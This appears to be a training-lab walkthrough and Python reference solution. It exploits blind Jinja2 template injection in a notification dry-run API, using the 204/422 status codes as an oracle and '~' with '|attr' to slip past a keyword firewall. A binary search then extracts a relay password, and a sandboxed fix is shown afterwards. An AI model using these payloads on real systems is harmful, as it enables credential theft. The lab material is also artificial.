# Walkthrough: Notification dry-run (REST-VH-02)

**Engine:** Jinja2 3.1.6 on Python 3.12 (worker `api-vh-dry-run`) · **Account:** `priya.raman` ·
**API:** REST v3 (preview), `http://127.0.0.1:8580/api/v3`

The goal is the outbound mail relay's 8-character password (lowercase letters and digits), submitted on the lab
page. The dry run never returns text: only a status code.

## 1. One content type, no body

Sign in as `priya.raman` and copy the key from **My account → API access**:

```bash
export KEY=<your key from /account>
curl -s http://127.0.0.1:8580/api/v3/openapi.json | jq -c '.paths["/notifications/dry-run"].post | {description, content: (.requestBody.content|keys)}'
```

```json
{"description":"Applies a JSON merge patch (RFC 7396) to a saved notification template's subject and body, renders it for a purchase request and reports whether it would be delivered: 204 when it would be sent, 422 when it would not (or could not be rendered). Nothing is returned and nothing is saved. 120 dry runs a minute per key.","content":["application/merge-patch+json"]}
```

Plain JSON is refused; an empty merge patch dry-runs the saved notification unchanged:

```bash
curl -s http://127.0.0.1:8580/api/v3/notifications/dry-run -H "X-API-Key: $KEY" -H "Content-Type: application/json" -d '{"body":"Hello"}'
# {"error":{"code":"unsupported_media_type","message":"Send the changes as a JSON merge patch (application/merge-patch+json)."}}

curl -s -i http://127.0.0.1:8580/api/v3/notifications/dry-run -H "X-API-Key: $KEY" \
  -H "Content-Type: application/merge-patch+json" -d '{}' | grep -E '^HTTP|RateLimit'
# HTTP/1.1 204 NO CONTENT
# X-RateLimit-Limit: 120
# X-RateLimit-Remaining: 118
```

The saved notification (template 1, the default of the `template` query parameter) is written in the workflow
template language, like the notifications under **Workflows**: its subject is
`Approval needed: {{ request.number }} ({{ request.department }})`.

## 2. A yes/no question

Define `d` to send one patched body and print the status and any firewall rule:

```bash
d() { curl -s -o /dev/null -w "%{http_code} %header{x-firewall-rule}\n" http://127.0.0.1:8580/api/v3/notifications/dry-run \
        -H "X-API-Key: $KEY" -H "Content-Type: application/merge-patch+json" -d "$1"; }
d '{"body":""}'                                        # 422: an empty message is not sent
d '{"body":"{% if 7*7 == 49 %}x{% endif %}"}'          # 204
d '{"body":"{% if 7*7 == 50 %}x{% endif %}"}'          # 422
d '{"body":"{% if %}"}'                                # 422: render errors look the same
d '{"body":"{% if tenant %}x{% endif %}"}'             # 204: the tenant is in the context
```

A message that prints something only when a condition holds turns the status code into one bit: 204 means true,
422 means false.

## 3. The firewall

The obvious condition is refused before it is rendered:

```bash
d '{"body":"{{ tenant.mail_relay.password }}"}'       # 403 NF-2001
d '{"body":"{{ tenant.mail_relay }}"}'                # 403 NF-2002
d "{\"body\":\"{{ tenant['mail_re'] }}\"}"            # 403 NF-2003
d '{"body":"{{ tenant.__class__ }}"}'                 # 403 NF-2004
```

The rules refuse `password`, `relay`, `[` and `__` anywhere in a value, and anything over 200 characters. They read
the text sent, not what the template builds: Jinja2's `~` joins strings and the `attr` filter looks up an
attribute by a name computed at run time.

```bash
d "{\"body\":\"{% if tenant|attr('mail_re'~'lay') %}x{% endif %}\"}"                                       # 204
d "{\"body\":\"{% if (tenant|attr('mail_re'~'lay')|attr('pass'~'word')) is string %}x{% endif %}\"}"        # 204
d "{\"body\":\"{% if (tenant|attr('mail_re'~'lay')|attr('pass'~'word'))|length == 8 %}x{% endif %}\"}"      # 204
```

## 4. Extract the password

Strings compare character by character, so `password >= prefix + c` holds exactly when the next character is `c`
or later. With the alphabet in order (`0-9` before `a-z`), a binary search finds each character in about six dry
runs:

```bash
d "{\"body\":\"{% if (tenant|attr('mail_re'~'lay')|attr('pass'~'word')) >= 'k' %}x{% endif %}\"}"          # 422
```

Here the first character is before `k`; the search continues with `5`, `a`, `f` … `solution.py` below does this
for all eight characters (41 to 48 dry runs, well inside 120 a minute; on a `429` it waits for `Retry-After`)
and confirms the result with `==`.

## 5. Submit it

Open the lab page, enter the password under **Check your solution** and submit. The validator compares it with the
password it generated at the last reset: *The mail-relay password was extracted character by character through
the notification test and submitted*. The script submits it the same way when you pass `--academy`.

## 6. Why it works

`notification_dry_run()` accepts only a merge patch, screens it with the `NF` rule set and sends subject, body and
the sample request to `api-vh-dry-run`. `vulnerable_dry_run()` renders the body with `jinja2.Environment()` and a
`Tenant` object whose `mail_relay` holds the relay credentials, then answers 204 for a non-empty message and 422
for an empty one or any error. Hiding the output hides nothing: a condition decides the status code, and the
firewall only blocks spellings.

## 7. The fix

On the patched build the calibration still works (`7*7 == 49` gives 204), but every question about the password
answers 422:

```bash
d "{\"body\":\"{% if (tenant|attr('mail_re'~'lay')|attr('pass'~'word')) is string %}x{% endif %}\"}"        # 422
d '{"body":"{% if tenant.name %}x{% endif %}"}'                                                            # 204
```

`secure_dry_run()` renders in an `ImmutableSandboxedEnvironment` with plain data: the tenant is its name and support
address, and the relay credentials stay with the mailer. The saved notification and legitimate patches still give
204.

## 8. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580 --academy http://127.0.0.1:8590
```

```
[0] signed in as priya.raman; API key nfk_f66c…
[1] application/json: 415; merge patch of nothing (the saved message): 204
[2] direct reference: 403 NF-2001
[3] (tenant|attr('mail_re'~'lay')|attr('pass'~'word')) is a string: 204
    g
    g5
    g5x
    g5xn
    g5xnw
    g5xnw1
    g5xnw1s
    g5xnw1ss
[4] relay password g5xnw1ss (41 dry runs, confirmed with ==)
[5] submitted on the lab page: accepted, lab solved
OBJECTIVE: the mail relay password is g5xnw1ss
```

It takes a few seconds. On the patched build it stops with `BLOCKED at step 3: the template context holds no relay
password (every check answers 422)` and exits with status 1, without submitting anything.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""REST-VH-02 Notification dry-run: a status code is the only answer. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580 --academy http://127.0.0.1:8590

The v3 dry run takes only a JSON merge patch and answers 204 (the message would be sent) or 422 (it would not,
or it could not be rendered), with no body. The script gets past the API firewall (no "password", "relay", "["
or "__") by building the attribute names with ~ and |attr, extracts the 8-character mail relay password with a
binary search (about 6 dry runs a character, well under the 120 a minute limit) and submits it on the lab page.
Python 3 standard library only. Exit status 0: the dashboard accepted the password; 1: a step was blocked (the
patched build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB_ID = "api-rest-vh-status-oracle"
DRY_RUN = "/api/v3/notifications/dry-run"
MERGE_PATCH = "application/merge-patch+json"
ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"       # sorted: digits before letters
LENGTH = 8
# tenant.mail_relay.password without the words, the brackets or the underscores the firewall refuses
PASSWORD = "(tenant|attr('mail_re'~'lay')|attr('pass'~'word'))"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


class Browser:
    """A cookie-keeping browser session for HTML forms with a CSRF token."""

    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()


class NexaFlow(Browser):
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        super().__init__(app)
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def api(self, method: str, path: str, body=None, headers: dict | None = None,
            content_type: str = "application/json") -> Response:
        hdrs = {"X-API-Key": self.key, **(headers or {})}
        data = None
        if body is not None:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
            hdrs["Content-Type"] = content_type
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=hdrs)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def dry_run(nf: NexaFlow, body: str, content_type: str = MERGE_PATCH) -> Response:
    """One dry run of notification template 1 with a patched body; waits out the rate limit if it is reached."""
    while True:
        r = nf.api("POST", DRY_RUN, {"body": body}, content_type=content_type)
        if r.status != 429:
            return r
        time.sleep(int(r.headers.get("Retry-After") or 5))


def deliverable(nf: NexaFlow, condition: str) -> bool:
    r = dry_run(nf, "{%% if %s %%}x{%% endif %%}" % condition)
    if r.status not in (204, 422):
        raise Blocked(f"unexpected answer {r.status}: {r.text[:200]}")
    return r.status == 204


def extract(nf: NexaFlow) -> tuple[str, int]:
    """Binary search, one character at a time: password >= prefix + c holds exactly when the next character is c
    or later, so the largest such c is the next character."""
    found, checks = "", 0
    for _ in range(LENGTH):
        low, high = 0, len(ALPHABET) - 1
        while low < high:
            mid = (low + high + 1) // 2
            checks += 1
            if deliverable(nf, f"{PASSWORD} >= '{found + ALPHABET[mid]}'"):
                low = mid
            else:
                high = mid - 1
        found += ALPHABET[low]
        print(f"    {found}")
    return found, checks


def submit(academy: str, secret: str) -> bool:
    """Submit the password on the lab page, the way the dashboard's form does, and read the lab's status."""
    dashboard = Browser(academy)
    try:
        dashboard.post_form(f"/labs/{LAB_ID}/submit", {"secret": secret}, csrf_from=f"/labs/{LAB_ID}")
        for _ in range(20):
            status = json.loads(dashboard.page(f"/api/labs/{LAB_ID}/status"))
            if status.get("solved"):
                return True
            time.sleep(0.5)
    except (urllib.error.URLError, ValueError, AttributeError) as exc:
        raise Blocked(f"step 5: the dashboard at {academy} did not take the answer ({exc})") from None
    return False


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. A dry run is a merge patch of a saved notification; anything else is 415.
    plain = dry_run(nf, "Hello", content_type="application/json")
    saved = nf.api("POST", DRY_RUN, {}, content_type=MERGE_PATCH)
    print(f"[1] application/json: {plain.status}; merge patch of nothing (the saved message): {saved.status}")

    # 2. The firewall reads every decoded value.
    direct = dry_run(nf, "{{ tenant.mail_relay.password }}")
    print(f"[2] direct reference: {direct.status} {direct.headers.get('X-Firewall-Rule')}")

    # 3. A condition is the oracle: 204 when it holds, 422 when it does not.
    if not (deliverable(nf, "7*7 == 49") and not deliverable(nf, "7*7 == 50")):
        raise Blocked("step 3: conditions do not change the answer")
    if not deliverable(nf, f"{PASSWORD} is string"):
        raise Blocked("step 3: the template context holds no relay password (every check answers 422)")
    print(f"[3] {PASSWORD} is a string: 204")

    # 4. Extract it.
    secret, checks = extract(nf)
    if not deliverable(nf, f"{PASSWORD} == '{secret}'"):
        raise Blocked(f"step 4: the extracted value {secret} does not match")
    print(f"[4] relay password {secret} ({checks} dry runs, confirmed with ==)")

    # 5. Submit it on the dashboard.
    if not submit(args.academy, secret):
        raise Blocked("step 5: the dashboard did not accept the password")
    print("[5] submitted on the lab page: accepted, lab solved")
    return secret


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--academy", default="http://127.0.0.1:8590", help="training dashboard base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        secret = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the mail relay password is {secret}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
